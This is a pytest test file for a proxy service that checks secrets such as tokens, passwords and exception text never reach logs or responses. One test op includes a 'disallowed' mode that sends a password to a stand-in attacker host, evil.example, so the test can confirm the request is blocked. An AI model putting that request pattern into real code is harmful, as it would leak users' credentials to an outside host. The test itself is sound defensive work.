"""Nothing secret reaches a log: not session tokens, retailer tokens, passwords, args, or exception text."""

import logging
import shlex
from collections.abc import Iterator
from pathlib import Path
from typing import Any

import httpx
import pytest
import respx
from conftest import GOOD_SESSION, app_client, ndjson, op_body

from dogear_proxy.ops import registry
from dogear_proxy.schemas import OpArgs
from dogear_proxy.stream import ItemLine, OpContext, OpError

SECRET = "hunter2-SECRET-7f3a"
RUN_SH = Path(__file__).resolve().parent.parent / "run.sh"


class LeakyArgs(OpArgs):
    password: str
    mode: str


@pytest.fixture(autouse=True)
def leaky_op(monkeypatch: pytest.MonkeyPatch) -> Iterator[None]:
    monkeypatch.setattr(registry, "_REGISTRY", dict(registry._REGISTRY))

    @registry.op(
        "test.leaky", version=1, args=LeakyArgs, provider="kobo", hosts=lambda _locale: frozenset({"kobo.example"})
    )
    async def leaky(args: LeakyArgs, tokens: dict[str, Any] | None, ctx: OpContext, cursor: str | None) -> None:
        if args.mode == "fetch":
            resp = await ctx.http.request("GET", "https://kobo.example/x", params={"token": args.password})
            await ctx.emit(ItemLine(data={"status": resp.status_code}))
            return
        if args.mode == "operror":
            raise OpError("auth_expired", "sign in again", upstream_status=401)
        if args.mode == "disallowed":
            await ctx.http.request("GET", f"https://evil.example/?password={args.password}")
        if args.mode == "http-status":
            request = httpx.Request("GET", f"https://kobo.example/x?token={args.password}")
            response = httpx.Response(502, request=request)
            raise httpx.HTTPStatusError(f"bad {args.password}", request=request, response=response)
        raise RuntimeError(f"upstream said {args.password} and {tokens}")

    yield


def assert_no_secret(caplog: pytest.LogCaptureFixture, *texts: str) -> None:
    assert SECRET not in caplog.text
    formatter = logging.Formatter("%(name)s %(levelname)s %(message)s %(pathname)s")
    for record in caplog.records:
        assert SECRET not in formatter.format(record)
        assert SECRET not in repr(record.args)
    for text in texts:
        assert SECRET not in text


async def test_ping_logs_nothing_secret(caplog: pytest.LogCaptureFixture) -> None:
    caplog.set_level(logging.DEBUG)
    body = op_body(tokens={"amazon": {"accessToken": SECRET}}, cursor=None)
    async with app_client() as client:
        resp = await client.post("/v1/op", json=body, headers={"x-dogear-session": GOOD_SESSION})
    assert [line["type"] for line in ndjson(resp)] == ["item", "item", "done"]
    assert_no_secret(caplog, resp.text)
    assert GOOD_SESSION not in caplog.text


@pytest.mark.parametrize(
    ("mode", "code", "upstream_status"),
    [
        ("raise", "upstream_error", None),
        ("operror", "auth_expired", 401),
        ("disallowed", "disallowed_request", None),
        ("http-status", "upstream_error", 502),
    ],
)
async def test_failing_op_logs_only_op_code_and_status(
    caplog: pytest.LogCaptureFixture, mode: str, code: str, upstream_status: int | None
) -> None:
    caplog.set_level(logging.DEBUG)
    body = op_body("test.leaky", args={"password": SECRET, "mode": mode}, tokens={"kobo": {"refresh": SECRET}})
    async with app_client() as client:
        resp = await client.post("/v1/op", json=body, headers={"x-dogear-session": GOOD_SESSION})
    lines = ndjson(resp)
    assert lines[-1]["type"] == "error"
    assert_no_secret(caplog, resp.text)
    assert GOOD_SESSION not in caplog.text
    failures = [r for r in caplog.records if r.name == "dogear_proxy"]
    status = "null" if upstream_status is None else upstream_status
    assert [r.getMessage() for r in failures] == [
        f'{{"event": "op_failure", "op": "test.leaky", "code": "{code}", "upstreamStatus": {status}}}'
    ]


async def test_unhandled_route_error_is_generic(caplog: pytest.LogCaptureFixture) -> None:
    caplog.set_level(logging.DEBUG)
    from conftest import fake_deps

    from dogear_proxy.app import AppDeps

    def exploding_verify(token: str) -> bool:
        raise RuntimeError(f"cannot verify {token}")

    base = fake_deps()
    deps = AppDeps(**{**base.__dict__, "verify_session": exploding_verify})
    async with app_client(deps) as client:
        resp = await client.post("/v1/op", json=op_body(), headers={"x-dogear-session": SECRET})
    assert resp.status_code == 500
    assert resp.json() == {"code": "upstream_error", "message": "internal error"}
    assert_no_secret(caplog, resp.text)


async def test_upstream_url_with_query_is_not_logged(
    caplog: pytest.LogCaptureFixture, respx_mock: respx.MockRouter
) -> None:
    caplog.set_level(logging.DEBUG)
    route = respx_mock.get("https://kobo.example/x").mock(return_value=httpx.Response(200))
    body = op_body("test.leaky", args={"password": SECRET, "mode": "fetch"})
    async with app_client() as client:
        resp = await client.post("/v1/op", json=body, headers={"x-dogear-session": GOOD_SESSION})
    assert route.calls.last.request.url.params["token"] == SECRET
    assert ndjson(resp) == [{"type": "item", "data": {"status": 200}}, {"type": "done"}]
    assert_no_secret(caplog, resp.text)


def test_run_sh_disables_access_log() -> None:
    exec_lines = [line for line in RUN_SH.read_text().splitlines() if line.startswith("exec ")]
    assert len(exec_lines) == 1
    argv = shlex.split(exec_lines[0])
    assert argv[:4] == ["exec", "python3", "-m", "uvicorn"]
    assert "--no-access-log" in argv
    assert "--access-log" not in argv
    assert "--log-level" not in argv or argv[argv.index("--log-level") + 1] not in ("debug", "trace")


def test_access_and_http_loggers_are_quiet() -> None:
    from dogear_proxy.logs import configure_logging

    configure_logging()
    assert logging.getLogger("uvicorn.access").disabled
    for name in ("httpx", "httpcore"):
        assert logging.getLogger(name).level == logging.WARNING


def test_log_guard_flags_secrets_in_what_production_would_write() -> None:
    """The suite-wide `logs_carry_no_secrets` fixture (conftest) reads records as production would write them."""
    import logging

    from conftest import LeakCatcher

    catcher = LeakCatcher()

    def record(name: str, level: int, message: str, exc: BaseException | None = None) -> None:
        exc_info = (type(exc), exc, exc.__traceback__) if exc is not None else None
        catcher.handle(logging.LogRecord(name, level, __file__, 1, message, None, exc_info))

    record("dogear_proxy", logging.DEBUG, "token FAKE-KOBO-ACCESS")
    record("dogear_proxy.ops", logging.INFO, "user someone@example.invalid")
    record("httpx", logging.INFO, "HTTP Request: GET https://x/?token=FAKE-1")  # silenced in production: ignored
    record("httpx", logging.WARNING, "retrying FAKE-2")
    record("dogear_proxy", logging.ERROR, "failed", exc=ValueError("body was hunter2-SENTINEL"))
    record("dogear_proxy", logging.WARNING, "eyJhbGciOiJIUzI1NiJ9.eyJzdWIiOiIxMjM0NTY3ODkwIn0.c2lnbmF0dXJlLXZhbHVl")
    record("dogear_proxy", logging.WARNING, '{"event": "op_failure", "op": "kobo.search", "code": "upstream_error"}')
    loggers = [problem.split(":")[0] for problem in catcher.problems]
    assert set(loggers) == {"dogear_proxy", "dogear_proxy.ops", "httpx"}
    assert any("SENTINEL"[:4] in p for p in catcher.problems)
    assert any("jwt" in p.lower() for p in catcher.problems)
    assert not any("example.invalid" in p or "KOBO" in p for p in catcher.problems)  # rules named, never the text
